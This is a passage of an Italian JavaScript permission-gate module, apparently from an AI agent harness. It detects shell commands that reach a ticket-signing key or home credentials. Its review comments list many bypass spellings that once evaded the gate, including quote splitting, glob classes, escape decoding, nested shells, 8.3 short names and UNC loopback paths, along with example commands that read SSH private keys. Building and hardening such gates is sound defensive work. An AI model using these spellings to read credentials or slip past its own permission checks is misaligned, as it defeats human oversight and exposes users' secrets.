const COMANDO_DEI_BIGLIETTI = /(?:^|[^a-z0-9])biglietto-talos(?:\.mjs)?(?:$|[^a-z0-9])/iu;
/*
 * ⛔ S5 della revisione cloud della PR 20 (04/11/2026): `\.chiave` dopo un nome qualunque prendeva anche le parole del codice (`fuoriDalProgetto.chiave`, 57 volte in 27
 *   file nostri), e un `grep` comune chiedeva la carta anche in Accesso pieno. La chiave dei biglietti ha UN nome: `<porta>.chiave` (`scripts/biglietto-talos.mjs:22-24`).
 *   Si riconosce allora la cartella, oppure un nome di file la cui radice può essere una porta: dopo l'ultimo separatore (`/`, `\`, `=`, `@`, `:`, `,`, `;`) niente
 *   lettere fuori dalle classi, cioè cifre, jolly, `?`, `*` o classi (`4174.chiave`, `*.chiave`, `$P.chiave`, `f=@4174.chiave`). Come Hermes, che riconosce un percorso
 *   sensibile dal NOME del file e non da una parola nel testo (`agent/file_safety.py:176-219`).
 */
const CHIAVE_DEI_BIGLIETTI = /\.talos-biglietti/iu;
const NOME_DELLA_CHIAVE = /(?:^|[/\\=@:,;])([^/\\=@:,;]*)\.chiave(?=$|[^a-z0-9])/giu;
/** La radice di un nome `<radice>.chiave` può essere una porta? Niente lettere fuori dalle classi `[..]`, e almeno un carattere. */
function radiceDaPorta(radice) {
  const fuoriDalleClassi = radice.replace(/\[[^\]]*\]/gu, '0');
  return fuoriDalleClassi !== '' && !/[a-z]/iu.test(fuoriDalleClassi);
}
function nominaLaChiave(parola) {
  for (const m of parola.matchAll(NOME_DELLA_CHIAVE)) if (radiceDaPorta(m[1])) return true;
  return false;
}
const NOMI_DEL_COMANDO = Object.freeze(['biglietto-talos.mjs', 'biglietto-talos']);

/*
 * ⛔ N11 della quarta revisione (03/11/2026 sera): la guardia era una lista di nomi, e la shell riscrive il testo DOPO che la guardia l'ha letto (la classe GuardFall,
 *   Adversa/CSA 30/06/2026; «One Goal, Many Commands», arXiv 2606.15549). `[a-c]iglietto`, `[!x]`, `[[:alpha:]]`, `{b..b}`, `b$'\x69'glietto`, `b${X:-i}glietto` passavano.
 *   La cura non allunga la lista: si legge il comando come lo legge la shell, parola per parola, con lo stesso lettore del controllo dei segreti (`paroleDellaShell`:
 *   apici e barre tolti, `$'..'` decodificato, ogni sostituzione che il testo non dice diventa il jolly), le graffe espanse (`espandiGraffe`), una sequenza `{a..b}`
 *   scritta per esteso come fa bash, o il jolly se non si può (`formeDellaParola`, dai buchi della guardia), le classi `[..]` come classi (`combaciatoreDelSegmento`). Poi ogni parola si confronta coi nomi COME UN GLOB: se può voler dire il comando, la
 *   cartella o la chiave, si chiede. Nel dubbio si chiede, anche se il lettore lancia. È il principio di Claude Code (2.1.317: un nodo che non si può verificare prima
 *   è «too-complex» e chiede), di Codex (`shell-command/src/bash.rs:260-273`, `is_literal_word_or_number`: una parola con `{}*?[]\~^#$` o apici inversi non è una prova del nome vero) e di OpenCode («opaque»).
 * ⛔ Il tetto delle interruzioni: perché una parola chieda servono lettere scritte che portino al nome. Il comando: almeno una lettera sua prima di `.mjs` (o due classi);
 *   la chiave: almeno tre lettere o classi nell'estensione (`*.c*` resta libero); la cartella: un nome nascosto come prima (N7), oppure quattro lettere o classi. Misurato
 *   su dieci comandi tipici: zero carte prima, zero dopo (`CURE-N11-G1-2026-11-03.md`).
 * ⛔ RESTA FUORI, detto: una parola fatta SOLO di sostituzioni (`node "$S"`, `node $(cat nome)`): il testo non dice niente e chiedere lì vorrebbe dire chiedere a ogni
 *   `node "$FILE"`. Restano fuori anche `eval`, un nome costruito dentro un programma (`node -e "…'/.talos-'+'biglietti'…"`) e un comando copiato sotto un altro nome.
 *   Una variabile assegnata prima e usata DENTRO una parola con lettere sue (`f=igliett; node b${f}o-talos.mjs`) invece chiede: il jolly copre qualunque valore.
 *   È attrito sul testo, non un confine: il confine è altrove (`src/gettone.mjs`).
 */
/*
 * ⛔ Buchi della guardia (revisione di Performance, 03/11/2026 notte; `BUCHI-GUARDIA-2026-11-04.md`, fonti `FONTI-BUCHI-GUARDIA-2026-11-04.md`):
 *   - F1 (S2): `bash -c "node bigl''ietto-talos.mjs"`. Nella lettura appiattita gli apici SEPARAVANO le parole (`bigl` + `ietto-talos.mjs`), mentre la shell che
 *     rilegge il testo li toglie e le unisce. Due cure: (a) il codice annidato si rilegge DAVVERO come un comando, con le stesse letture, come fa già il controllo dei
 *     segreti e come fanno Hermes (`tools/approval_detection.py:993-1020`, il carico di `-c` diventa una variante a sé) e Continue (`evaluateTerminalCommandSecurity.ts:
 *     245-256`, le sostituzioni si valutano di nuovo): `$(..)`, apici inversi, `bash -c`, `powershell -c`, `cmd /c`, `iex`; (b) una quarta lettura con gli apici TOLTI,
 *     non sostituiti, come la normalizzazione di Hermes (`approval_detection.py:536-538`, `r''m → rm`): copre chi rilegge un testo senza che lo riconosciamo come
 *     interprete (`ssh casa '…'`, `su -c '…'`, `watch '…'`).
 *   - F2 (S2): le variabili di cmd valgono il jolly nella lettura di cmd e PowerShell (`variabiliDiCmd`, vedi `VARIABILE_DI_CMD`).
 *   - S3: le sequenze `{x..y}` si scrivono per esteso (`formeDellaParola`), la stessa funzione del controllo dei segreti.
 *   Oltre quattro livelli di codice annidato, oltre `LETTURE_ANNIDATE.testi` testi o `LETTURE_ANNIDATE.caratteri` caratteri riletti, si chiede (il lettore lancia, e il
 *   cancello nel dubbio chiede).
 * ⛔ RESTA FUORI, detto (F3, S3): un nome COSTRUITO da un'espressione, come la concatenazione di PowerShell `node ("bigl"+"ietto-talos.mjs")`,
 *   `powershell -c "node ('bigl'+'ietto-talos.mjs')"` o `$n='bigl'+'ietto-talos.mjs'; node $n`. È il limite 2 qui sopra (un nome costruito dentro un programma): per
 *   leggerlo bisogna valutare l'espressione (Microsoft Learn, about_Arithmetic_Operators: `+` concatena le stringhe), cosa che fa un interprete, non un lettore di
 *   parole. Codex rifiuta per intero un comando PowerShell con un'espressione (`powershell_parser.ps1:118-150`: solo costanti, il resto è «unsupported»). È attrito,
 *   non un confine: il confine resta `src/gettone.mjs`.
 */
const LETTURE_ANNIDATE = Object.freeze({ profondita: 4, testi: 32, caratteri: 1_000_000 });
function paroleDaGiudicare(comando) {
  const parole = new Set();
  const speso = { testi: 0, caratteri: 0 };
  const leggi = (testo, profondita) => {
    /* Quattro letture. La barra rovescia come la toglie sh (`bigliett\o`) e come separatore di cmd e PowerShell (`$HOME\.talos-bigliett[h-j]\x`), dove valgono anche le
       variabili di cmd. La terza è «appiattita»: `$(`, apici e apici inversi separano le parole (le parentesi le separa già il lettore). La quarta toglie gli apici senza
       separare (F1). */
    const appiattito = testo.replace(/\$\(|[`'"]/gu, ' ');
    const senzaApici = testo.replace(/\$\(|`/gu, ' ').replace(/['"]/gu, '');
    /* una lettura uguale a una già fatta non dice niente di nuovo: la seconda cambia qualcosa solo con una `\` o una variabile di cmd, le altre solo con apici o `$(` */
    const letture = [[testo, false]];
    if (testo.includes('\\') || haVariabiliDiCmd(testo)) letture.push([testo, true]);
    if (appiattito !== testo) letture.push([appiattito, false]);
    if (senzaApici !== testo && senzaApici !== appiattito) letture.push([senzaApici, false]);
    const viste = new Set();
    for (const [testoDelComando, windows] of letture) {
      for (const { testo: scritta } of paroleDellaShell(testoDelComando, { barraDiWindows: windows, variabiliDiCmd: windows })) {
        if (viste.has(scritta)) continue;
        viste.add(scritta);
        const { parole: forme, troppe, testo: parola } = formeDellaParola(scritta);
        for (const forma of forme) parole.add(forma);
        /* oltre il tetto delle forme ogni graffa rimasta vale il jolly: un insieme più largo, mai più stretto */
        if (troppe) {
          let largo = parola;
          while (/\{[^{}]*\}/u.test(largo)) largo = largo.replace(/\{[^{}]*\}/gu, JOLLY);
          parole.add(largo);
        }
      }
    }
    /* F1: il codice annidato che la shell esegue, riletto come un comando a sé.
       ⛔ S6 della revisione cloud della PR 20 (04/11/2026): il corpo di un heredoc col delimitatore fra virgolette (`cat > f <<'EOF'`) è testo, la shell non
       ci esegue né `$(..)` né apici inversi (bash, «Here Documents»: «If any part of word is quoted … the lines in the here-document are not expanded»). Contarli
       faceva scattare «troppo complesso» per un README con 33 apici inversi. Come la guardia dei segreti (`nominaUnSegretoPerGlob`), le sostituzioni si cercano
       senza quei corpi; le PAROLE del corpo si leggono ancora qui sopra (un `node <<'EOF'` è un programma, Hermes `approval_detection.py:1010-1011`). */
    const senzaCorpi = senzaCorpiDiHeredoc(testo);
    const interpreti = comandiDegliInterpreti(senzaCorpi);
    if (interpreti.troppi) throw new Error('troppi interpreti annidati');
    for (const interno of [...sostituzioniDiComando(senzaCorpi), ...interpreti]) {
      speso.testi += 1;
      speso.caratteri += interno.length;
      if (profondita >= LETTURE_ANNIDATE.profondita || speso.testi > LETTURE_ANNIDATE.testi || speso.caratteri > LETTURE_ANNIDATE.caratteri) throw new Error('codice annidato oltre il tetto');
      leggi(interno, profondita + 1);
    }
  };
  leggi(comando, 0);
  return parole;
}
/** Le lettere scritte in un nome, fuori dalle classi, e le classi che stringono (`[b]`, `[a-c]`; non `[!x]`): quanto il nome dice di sé. */
function lettereScritte(nome) {
  let lettere = 0;
  let classi = 0;
  for (let i = 0; i < nome.length; i += 1) {
    if (nome[i] === '[') {
      const classe = traduciClasse(nome, i);
      if (classe) { if (!classe.regex.startsWith('[^')) classi += 1; i = classe.fine; continue; }
    }
    if (/[a-z0-9]/iu.test(nome[i])) lettere += 1;
  }
  return { lettere, classi };
}
/*
 * ⛔ Blocco dopo (punto 4, 04/11/2026): il NOME CORTO 8.3 di Windows. `BIGLIE~1.MJS` apre `biglietto-talos.mjs`, `TALOS-~1` la cartella `.talos-biglietti`,
 *   `4174~1.CHI` la chiave `4174.chiave`, e nessuno dei tre somiglia al nome lungo. Si riconosce dalla FORMA, senza leggere il disco (la corrispondenza vera non si
 *   può calcolare: dipende dall'ordine in cui i file sono nati, Microsoft Learn «Naming Files», `RtlGenerate8dot3Name`): una radice di 1-8 caratteri, `~`, un numero,
 *   un'estensione di al più tre, otto caratteri in tutto prima del punto. Chiede se la radice è l'inizio del nome lungo pulito (`BIGLIETTO-TALOS`, `TALOS-BIGLIETTI`:
 *   il punto iniziale cade) o la forma col riassunto (due lettere + quattro cifre esadecimali), e l'estensione è l'inizio di `MJS` (o manca); per la chiave basta
 *   l'estensione `CHI` nell'ultimo nome. Restano liberi `HEAD~1`, `PROGRA~1`, `DOCUME~1`, `RUNNER~1` (misurati, GR-22). ⛔ Resta fuori, detto: il nome corto dei
 *   SEGRETI (`.env`, `id_rsa`…) nel controllo dei segreti, che è un'altra lista e un altro giudizio; e un nome corto scritto con un jolly (`BIGL*~1.MJS`).
 */
const NOME_CORTO_8_3 = /^([^~.\s/]{1,8})~(\d{1,6})(?:\.([^.~\s/]{0,3}))?$/u;
function nomeCortoDeiBiglietti(nome, ultimo) {
  const m = NOME_CORTO_8_3.exec(nome);
  if (!m || m[1].length + 1 + m[2].length > 8) return false;
  const radice = m[1].toUpperCase();
  const estensione = (m[3] ?? '').toUpperCase();
  const daNome = (lungo) => (radice.length >= 2 && lungo.startsWith(radice)) || (radice.length === 6 && /^[0-9A-F]{4}$/u.test(radice.slice(2)) && lungo.startsWith(radice.slice(0, 2)));
  if (daNome('BIGLIETTO-TALOS') && 'MJS'.startsWith(estensione)) return 'comando';
  if (daNome('TALOS-BIGLIETTI') && estensione === '') return 'cartella';
  return ultimo && estensione === 'CHI' ? 'chiave' : false;
}
// La cartella delle chiavi scritta con un glob (`~/.talos-b*`, `~/.t*` seguito da un nome, `.talos-bigliett[i]`): quanto basta perché non sia un nome qualunque.
function globDellaCartellaDeiBiglietti(nomi) {
  /* `.*` da solo come ultimo nome è «tutti i file nascosti qui» e lo nomina già il controllo dei segreti (`c005-glob-sui-nomi-segreti`, GL-3) */
  return nomi.some((nome, i) => {
    if (!eUnGlob(nome) || !combaciatoreDelSegmento(nome, true)('.talos-biglietti')) return false;
    const sue = lettereScritte(nome);
    return nome.startsWith('.') ? i < nomi.length - 1 || sue.lettere >= 1 : sue.lettere + sue.classi >= 4;
  });
}
/*
 * ⛔ Decisione 155 dell'owner (04/11/2026, aggiornamento 17:02 del brief): in Accesso pieno la guardia dei biglietti si divide. Il NOME del
 *   comando, le parole `<porta>.chiave` e «troppo complesso» non fanno carte; la CARTELLA `~/.talos-biglietti` è una credenziale di casa
 *   (sta in `CREDENZIALI_DELLA_CASA.cartelle`), e leggerla resta la carta della 161 in ogni sua grafia della shell: per intero, con un glob,
 *   col nome corto 8.3 (`TALOS-~1`). Come Claude Code in `bypassPermissions`, che chiede ancora davanti a ciò che resta protetto
 *   (code.claude.com/docs/en/permission-modes, letta il 04/11/2026), e come Hermes, che riconosce un percorso sensibile dal NOME della
 *   cartella e non dal comando (`agent/file_safety.py:251-262`). Un lettore che lancia qui risponde «no»: il tetto non è una carta in Accesso pieno.
 */
function nominaLaCartellaDeiBiglietti(comando) {
  try {
    for (const parola of paroleDaGiudicare(String(comando ?? ''))) {
      if (CHIAVE_DEI_BIGLIETTI.test(parola)) return true;
      const nomi = parola.split('/').filter(Boolean);
      if (nomi.some((nome, i) => nomeCortoDeiBiglietti(nome, i === nomi.length - 1) === 'cartella')) return true;
      if (globDellaCartellaDeiBiglietti(nomi)) return true;
    }
    return false;
  } catch {
    return false;
  }
}
/** Una parola già letta come la shell: può voler dire il comando dei biglietti, la loro cartella o una chiave? */
function parolaDeiBiglietti(parola) {
  if (COMANDO_DEI_BIGLIETTI.test(parola) || CHIAVE_DEI_BIGLIETTI.test(parola) || nominaLaChiave(parola)) return true;
  const nomi = parola.split('/').filter(Boolean);
  if (nomi.some((nome, i) => nomeCortoDeiBiglietti(nome, i === nomi.length - 1))) return true;
  const base = nomi.at(-1) ?? '';
  /* un nome scritto per intero l'ha già trovato la riga sopra: da qui contano i glob e i jolly */
  const proprie = lettereScritte(base.replace(/\.m?js$/iu, ''));
  if ((proprie.lettere >= 1 || proprie.classi >= 2) && NOMI_DEL_COMANDO.some((nome) => combaciatoreDelSegmento(base, true)(nome))) return true;
  /* la chiave `<porta>.chiave`: la porta non si sa, si guarda l'estensione dopo l'ultimo punto scritto; S5: e una radice che può essere una porta */
  const estensione = base.slice(base.lastIndexOf('.') + 1);
  const sue = lettereScritte(estensione);
  const radice = base.slice(0, base.lastIndexOf('.')).split(/[=@:,;\\]/u).at(-1);
  if (base.includes('.') && sue.lettere + sue.classi >= 3 && radiceDaPorta(radice) && combaciatoreDelSegmento(estensione, true)('chiave')) return true;
  /* la cartella delle chiavi */
  return globDellaCartellaDeiBiglietti(nomi);
}
/** `'nomina'` (una parola può voler dire il comando, la cartella o la chiave), `'troppo-complesso'` (un tetto, o il lettore che lancia: si chiede lo stesso) o `false`. */
function nominaIlComandoDeiBiglietti(comando) {
  try {
    for (const parola of paroleDaGiudicare(String(comando ?? ''))) if (parolaDeiBiglietti(parola)) return 'nomina';
    return false;
  } catch {
    /* un cancello non lancia mai; nel dubbio chiede, e la carta dice perché (blocco dopo, punto 3) */
    return 'troppo-complesso';
  }
}
/** La segnalazione del comando dei biglietti: il `percorso` di sempre (è la chiave del consenso), il perché per la frase. */
const segnalazioneDeiBiglietti = (esito) => ({ classe: 'segreto', percorso: 'biglietto-talos', perche: esito === 'troppo-complesso' ? 'troppo-complesso' : 'biglietti', [ESITO_DEI_BIGLIETTI]: esito });
/*
 * ⛔ S10 della revisione cloud della PR 20 (04/11/2026): in Accesso pieno il kernel chiama `motivoDaChiedere` e poi `credenzialeDellaCasaLetta` sullo stesso comando
 *   (`talosHarness.mjs`, «credenzialeLetta»), e la guardia dei biglietti, la più cara (fino a quattro letture e 32 testi annidati), girava due volte. `motivoDaChiedere`
 *   la fa per PRIMA e risponde subito se scatta: la sua risposta dice già l'esito. Il segno è un simbolo: non esce in JSON, non arriva alla carta né al client.
 */
const ESITO_DEI_BIGLIETTI = Symbol('esitoDeiBiglietti');

/** La credenziale della casa che questa scrittura toccherebbe (`{ percorso }`, il percorso reale), o `null`. */
export function scritturaDiUnaCredenziale(percorso, { cartella, home = homeDiSistema(), realpathFn = realpathVero } = {}) {
  if (typeof percorso !== 'string' || percorso.trim() === '' || typeof home !== 'string' || home === '') return null;
  const reale = (p) => { try { return percorsoRealeAncheSeManca(p, realpathFn, [cartella, home]); } catch { return p; } };
  /* ⛔ 12/11/2026, giro 2: su Windows i posti di `postiPossibili` per un attrezzo dei file: la cartella della sessione (è lì che
     `scrivi` e `file_edit` aprono, anche `\cartella\file` senza disco e `X:file`) e il disco del processo, come la 0.2.1. Le grafie
     dello stesso disco scritte per esteso (`\\?\C:\…`, `\\.\C:\…`, `\\localhost\C$\…`) si riportano a `C:\…` come fa da sempre la
     lettura: prima passavano. Su ogni posto il percorso vero. Fuori da Windows la lettura è una, quella di sempre. */
  let posti;
  if (process.platform === 'win32') posti = postiPossibili(comeDiscoLocale(percorso), { cartella });
  else if (isAbsolute(percorso)) posti = [risolvi(percorso)];
  else if (typeof cartella === 'string' && cartella !== '') posti = [risolvi(cartella, percorso)];
  else return null;
  const casa = reale(risolvi(home));
  for (const candidato of posti) {
    const vero = reale(candidato);
    if (credenzialeSottoLaCasa(vero, casa)) return { percorso: vero };
  }
  return null;
}

/** Il confronto a parole con l'elenco: `assoluto` sta sotto `casa` e nomina una credenziale (mai `.ssh/config`)? */
function credenzialeSottoLaCasa(assoluto, casa) {
  return credenzialeDellaCasaToccata(assoluto, casa) !== null;
}

/** La voce dell'elenco che `assoluto` tocca (`{ voce, profondita }`: i pezzi di `assoluto` sotto la casa), o `null`. */
function credenzialeDellaCasaToccata(assoluto, casa) {
  const relativo = relativoA(casa, assoluto);
  if (relativo === '' || relativo.startsWith('..') || isAbsolute(relativo)) return null;
  const confronta = (x) => (process.platform === 'win32' ? x.toLowerCase() : x);
  /* senza lo stream di NTFS (K1) e senza il punto o lo spazio in coda, che Windows toglie aprendo (`.ssh.\id_rsa` è `.ssh\id_rsa`) */
  const segmenti = relativo.split(/[\\/]+/u).map((x) => confronta(x.replace(/:.*$/su, '').replace(/[. ]+$/u, ''))).filter(Boolean);
  const unito = segmenti.join('/');
  if (CREDENZIALI_DELLA_CASA.chiedono.includes(unito)) return null;
  if (segmenti.length === 1 && CREDENZIALI_DELLA_CASA.file.includes(segmenti[0])) return { voce: segmenti[0], profondita: 1 };
  const voce = CREDENZIALI_DELLA_CASA.cartelle.find((c) => unito === c || unito.startsWith(`${c}/`));
  return voce ? { voce, profondita: segmenti.length } : null;
}

/*
 * ⛔ Riverifica 2 del bugfixer (16/10/2026 notte, su 889bfe188): grafie dello STESSO disco locale che il confronto a parole non
 *   riconosceva, e che leggevano una credenziale senza carta in Full access:
 *   - `\\?\C:\…` e `\\.\C:\…` (lo spazio dei nomi di Win32 scritto per esteso);
 *   - `\\localhost\C$\…`, `\\127.0.0.1\C$\…`, `\\?\UNC\localhost\C$\…` (la condivisione amministrativa della macchina stessa);
 *   - `/mnt/c/…` (WSL) e `/c/…` (Git Bash), solo su Windows;
 *   - `%HOMEDRIVE%%HOMEPATH%` e `$env:HOMEDRIVE$env:HOMEPATH` (la casa in due pezzi).
 *   Qui si riportano al disco `C:\…` prima del confronto; il punto e lo spazio in coda a un segmento (Windows li toglie) li toglie
 *   `credenzialeDellaCasaToccata`. ⛔ Restano dichiarati: la casa Linux dentro WSL (`\\wsl$\…`, un'altra macchina) e i nomi corti 8.3
 *   (`PROGRA~1`), che a parole non si ricostruiscono senza toccare il disco.
 */
/*
 * ⛔ Riverifica 3 (16/10/2026 notte): sfuggivano ancora il NOME di questa macchina (`\\DESKTOP-…\C$`, il più realistico), ogni indirizzo
 *   di `127.0.0.0/8` e le sue forme corte (`\\127.0.0.2\C$`, `\\127.1\C$`), le graffe di PowerShell (`${env:USERPROFILE}`) e il percorso
 *   relativo al disco senza barra (`C:Users\…`, letto dalla radice: chiedere in più in un caso raro è il verso sicuro).
 */
const nomeDellaMacchina = (() => { try { return hostname(); } catch { return ''; } })();
const PER_ESPRESSIONE = (testo) => testo.replace(/[.*+?^${}()|[\]\\]/gu, '\\$&');
/* giro unico della riga 199 (A-R4): anche i punti in coda all'ospite, il 127/8 scritto come intero (`2130706433`; la regola è un po' più
   larga, ma qui leggere `C:` dà solo rifiuti in più) e il loopback IPv4 scritto in IPv6 (`[::ffff:127.0.0.1]`, `[::ffff:7f00:1]`) */
const QUESTA_MACCHINA = new RegExp(String.raw`^\\\\(?:[?.]\\UNC\\)?(?:localhost|127(?:\.\d{1,3}){1,3}|\[?::1\]?|0--1\.ipv6-literal\.net|21[34]\d{7}|\[?::ffff:(?:127(?:\.\d{1,3}){3}|7f[0-9a-f]{2}:[0-9a-f]{1,4})\]?`
  + (nomeDellaMacchina ? `|${PER_ESPRESSIONE(nomeDellaMacchina)}(?:\\.[^\\\\]*)?` : '') + String.raw`)\.*\\([A-Za-z])\$(\\.*)?$`, 'isu');
function comeDiscoLocale(testo, home) {
  let t = senzaFornitore(testo); // riga 199, giro unico: `FileSystem::` di PowerShell è lo stesso posto
  if (typeof home === 'string' && home !== '') {
    t = t.replace(/%HOMEDRIVE%%HOMEPATH%|\$env:HOMEDRIVE\$env:HOMEPATH|\$\{env:HOMEDRIVE\}\$\{env:HOMEPATH\}/giu, home);
    t = t.replace(/\$\{env:(?:USERPROFILE|HOME)\}|\$env:HOME(?![A-Za-z0-9_])/giu, home);
  }
  const b = t.replace(/\//gu, '\\');
  /* giro piccolo A1 (12/11/2026): anche `\??\C:\…` (lo spazio dei nomi NT scritto da sé: cmd `type` lo apre) e `GLOBALROOT\??\` dopo
     un prefisso (`\\?\GLOBALROOT\??\C:\…`: Node lo apre), anche con le barre raddoppiate dopo il prefisso e dopo GLOBALROOT
     (`\\?\\C:\\…`, Node apre anche quelle). Prima in Accesso pieno la chiave della casa scritta così non chiedeva. */
  const esteso = /^(?:\\\\[?.]\\+|\\\?\?\\+)(?:GLOBALROOT\\+\?\?\\+)?([A-Za-z]:(?:\\.*)?)$/isu.exec(b);
  if (esteso) return esteso[1];
  const amministrativa = QUESTA_MACCHINA.exec(b);
  if (amministrativa) return `${amministrativa[1]}:${amministrativa[2] ?? '\\'}`;
  /* giro 2 (12/11/2026): su Windows `X:rel` resta com'è, e le sue DUE letture le dà `postiPossibili` (la cartella corrente di quel
     disco, e la radice). Prima c'era solo la radice: `type C:..\..\.ssh\id_ed25519`, col progetto sotto la casa, non chiedeva. */
  const relativoAlDisco = process.platform === 'win32' ? null : /^([A-Za-z]):(?![\\/])(.+)$/su.exec(t);
  if (relativoAlDisco) return `${relativoAlDisco[1]}:/${relativoAlDisco[2]}`;
  return t;
}
/*
 * ⛔ Uscita di riparazione (owner 12/11/2026): `/x/…` e `/mnt/x/…`, con UNA lettera, su Windows hanno DUE letture, e qui si rendono
 *   tutte e due. Per un programma nativo (PowerShell, cmd, curl, node, python) è la cartella `\x` del disco corrente; per Git Bash e
 *   per WSL è il disco `x:`. Prima c'era solo la seconda: con la casa in `C:\T\casa`, `Get-Content /T/casa/.ssh/id_ed25519` leggeva
 *   la chiave senza carta in Accesso pieno, perché il controllo guardava un disco `T:` che non c'è. La lettura del sistema viene
 *   prima; chi chiama le guarda tutte e chiede se UNA tocca una credenziale: una carta in più in un caso raro, mai una in meno.
 *   Fonti (lette il 12/11/2026): nodejs.org/api/path.html, `path.resolve`; msys2.org/docs/filesystem-paths (la conversione vale
 *   solo per gli argomenti passati DA una shell MSYS2); Claude Code, note di rilascio («Windows: Fixed `rm -rf /c/Users/<name>` in
 *   Git Bash not asking in bypass permissions mode»: la lettura di Git Bash serve, e resta).
 */
function lettureDelDisco(t) {
  const unix = process.platform === 'win32' ? /^\/(?:mnt\/)?([A-Za-z])(\/.*)?$/su.exec(t) : null;
  return unix ? [t, `${unix[1]}:${unix[2] ?? '/'}`] : [t];
}
/*
 * ⛔ Uscita di riparazione, giro 2 (12/11/2026, dopo i tre revisori; giudice v1686). SOLO su Windows: fuori, chi chiama tiene la
 *   lettura di sempre. Un percorso può non dire tutto: `\cartella\file` non dice il disco, `X:file` non dice la cartella, `file`
 *   dipende da dove il comando si è spostato. Lo apre il sistema, e il cancello non sa quale lettura varrà: le rende TUTTE, e chi
 *   chiama fa su ognuna il controllo INTERO (nome, percorso vero, collegamento fisico, contenuto). Una carta in più in un caso raro,
 *   mai una in meno. La prima cura guardava gli altri dischi solo per nome, e toglieva il disco del processo: cinque carte perse.
 *   - senza disco: il disco della cartella della sessione (dove aprono gli attrezzi, e la shell appena parte); il disco del
 *     processo, come la 0.2.1 (niente di ciò che chiedeva smette di chiedere); per un comando, i dischi che il comando NOMINA
 *     (`X: && …`, `cd /d X:\`, `pushd`, `Set-Location`, una variabile che vale `X:\…`): è lì che può essersi spostato. Per le
 *     credenziali chi chiama aggiunge sempre il disco della casa (`casa`).
 *   - `X:rel`: la cartella corrente di quel disco (per il disco della sessione la sua cartella: cmd, PowerShell, Node) e la radice
 *     (Git Bash, e ogni disco che non è quello della sessione).
 *   - relativo, per chi segue il `cd` dello stesso comando (`seguiIlCd`): anche dalle cartelle in cui il comando si sposta.
 *   Fonti (lette il 12/11/2026): learn.microsoft.com/en-us/dotnet/standard/io/file-path-formats («If the path starts with a drive
 *   letter, volume separator, and no component separator, the last current directory set from the command shell for the specified
 *   drive is applied. If the last current directory wasn’t set, the drive alone is applied»); nodejs.org/api/path.html, `path.resolve`; Codex
 *   `codex-rs/utils/absolute-path/src/absolutize.rs:156-170` (senza disco: sul prefisso della base; `D:path`: sulla coda della base).
 */
const NESSUN_LUOGO = Object.freeze({ dischi: Object.freeze([]), cartelle: Object.freeze([]), troppe: false });
/** Oltre queste cartelle visitate in un comando solo non si segue più: chi chiama chiede «troppo complesso» (si fallisce chiusi). */
const TETTO_DEGLI_SPOSTAMENTI = 16;
const COMANDO_CHE_SPOSTA = /^(?:cd|chdir|pushd|sl|set-location|push-location)$/iu;
const OPZIONE_DELLO_SPOSTAMENTO = /^(?:\/d|--|-(?:path|literalpath|lp|pspath|passthru))$/iu;
/** Le parole che spostano o tornano indietro: per la carta non sono un percorso (vedi `credenzialeDellaCasaLetta`). */
const PAROLA_DELLO_SPOSTAMENTO = /^(?:cd|chdir|pushd|popd|sl|set-location|push-location|pop-location)$/iu;
const VARIABILE_DI_WINDOWS = /%([A-Za-z_][\w()]*)%|\$\{env:([A-Za-z_]\w*)\}|\$env:([A-Za-z_]\w*)/giu;
const discoDi = (p) => /^([A-Za-z]):/u.exec(String(p ?? ''))?.[1]?.toLowerCase() ?? null;

/**
 * Che cosa un comando dice dei posti in cui aprirà i suoi percorsi: i dischi che nomina (lettere minuscole) e le cartelle in cui
 * si sposta, in catena. A parole, senza toccare il disco. ⛔ Non è un parser: un disco raggiunto con un calcolo fatto mentre il
 * comando gira (`for`, una sostituzione) non si vede, ed è un limite dichiarato.
 */
function luoghiDelComando(comando, { cartella, home } = {}) {
  if (process.platform !== 'win32' || typeof comando !== 'string' || comando === '') return NESSUN_LUOGO;
  const dischi = new Set();
  for (const m of comando.matchAll(/(?<![A-Za-z0-9_])([A-Za-z]):/gu)) dischi.add(m[1].toLowerCase());
  if (home === undefined) home = homeDiSistema(); // chi non ha una casa da dare (le cartelle bloccate) usa quella del sistema
  const conCasa = typeof home === 'string' && home !== '';
  const discoDellaCasa = conCasa && discoDi(home) ? `${discoDi(home)}:` : null;
  const valoreDi = (nome) => {
    if (/^(?:USERPROFILE|HOME|HOMEDRIVE|HOMEPATH)$/iu.test(nome)) return conCasa ? home : null;
    const valore = process.env[nome];
    return typeof valore === 'string' && valore !== '' ? valore : null;
  };
  for (const m of comando.matchAll(VARIABILE_DI_WINDOWS)) { const disco = discoDi(valoreDi(m[1] ?? m[2] ?? m[3])); if (disco) dischi.add(disco); }
  if (conCasa && /(?:^|[\s;|&<>()`"'=,])~(?=$|[\\/\s;|&<>()`"'=,])|\$HOME(?![A-Za-z0-9_])|\$\{HOME\}/u.test(comando)) { const disco = discoDi(home); if (disco) dischi.add(disco); }
  const cartelle = [];
  let troppe = false;
  let spostamenti = 0;
  let correnti = typeof cartella === 'string' && cartella !== '' && !eDiRete(cartella) ? [risolvi(cartella)] : [];
  const parole = pezziDelComando(comando);
  for (let i = 0; i < parole.length && !troppe; i += 1) {
    if (!COMANDO_CHE_SPOSTA.test(parole[i])) continue;
    let j = i + 1;
    while (j < parole.length && OPZIONE_DELLO_SPOSTAMENTO.test(parole[j])) j += 1;
    if (j >= parole.length) continue;
    /* la casa in due pezzi (`%HOMEDRIVE%%HOMEPATH%`) è UNA casa: si legge prima delle variabili prese una per una, sennò la casa
       finisce scritta due volte e lo spostamento non si segue; `%HOMEDRIVE%` da solo è il disco della casa */
    const conIValori = comeDiscoLocale(parole[j], home).replace(VARIABILE_DI_WINDOWS, (tutto, a, b, c) => (/^HOMEDRIVE$/iu.test(a ?? b ?? c) ? discoDellaCasa : valoreDi(a ?? b ?? c)) ?? tutto);
    const scritto = conLaHomeEspansa(comeDiscoLocale(conIValori, home), home);
    /* una variabile che non si sa, un glob, la rete: non si segue (resta la cartella di prima) */
    if (scritto === '' || scritto.startsWith('//') || /[%$*?]/u.test(scritto)) continue;
    const nuove = [];
    for (const lettura of lettureDelDisco(scritto)) {
      if (/^[A-Za-z]:\//u.test(lettura)) nuove.push(risolvi(lettura));
      else for (const da of correnti) nuove.push(risolvi(da, lettura));
    }
    const uniche = [...new Map(nuove.map((p) => [p.toLowerCase(), p])).values()];
    if (uniche.length === 0) continue;
    correnti = uniche;
    /* giro unico (revisore C): il tetto conta gli SPOSTAMENTI verso un posto nuovo, non le letture: `cd /c/x` di Git Bash ha due
       letture (il disco `c:` e la cartella `\c\x`) e contava due, così bastavano nove `cd`. Col progetto su un altro disco ogni
